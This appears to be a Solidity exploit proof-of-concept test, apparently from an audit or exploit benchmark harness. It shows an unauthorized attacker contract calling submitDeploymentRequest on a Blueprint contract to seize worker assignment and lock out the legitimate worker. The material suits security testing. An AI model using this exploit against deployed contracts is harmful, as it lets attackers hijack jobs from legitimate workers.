// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprint_149_L01_r1 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract Attacker_149_L01_r1 {
    function claim(address bp, bytes32 projectId, bytes32 requestID) external {
        IBlueprint_149_L01_r1(bp).submitDeploymentRequest(projectId, requestID);
    }
}

contract Exploit_149_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address worker = workerAddress;
        address user = address(0xBEEF);

        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 p1 = keccak256("project-1");
        bytes32 r1 = _createRequest(user, p1, "proposal-1");
        bytes memory d1 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", p1, r1
        );
        vm.prank(worker);
        bool okBefore = _probe("workerClaim", address(blueprint), d1);
        assertTrue(okBefore, "legit worker could not claim before attack");

        bytes32 p2 = keccak256("project-2");
        bytes32 r2 = _createRequest(user, p2, "proposal-2");

        Attacker_149_L01_r1 attacker = new Attacker_149_L01_r1();
        attacker.claim(address(blueprint), p2, r2);

        (, address assigned) = blueprint.requestDeploymentStatus(r2);
        assertEq(assigned, address(attacker), "attacker was not assigned as worker");

        bytes memory d2 = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", p2, r2
        );
        vm.prank(worker);
        bool okAfter = _probe("workerClaim", address(blueprint), d2);
        assertFalse(okAfter, "legit worker still able to claim after attacker");
    }

    function _createRequest(address user, bytes32 projectId, string memory proposal)
        private
        returns (bytes32)
    {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(
            projectId, proposal, "https://app.crestal.network"
        );
    }
}
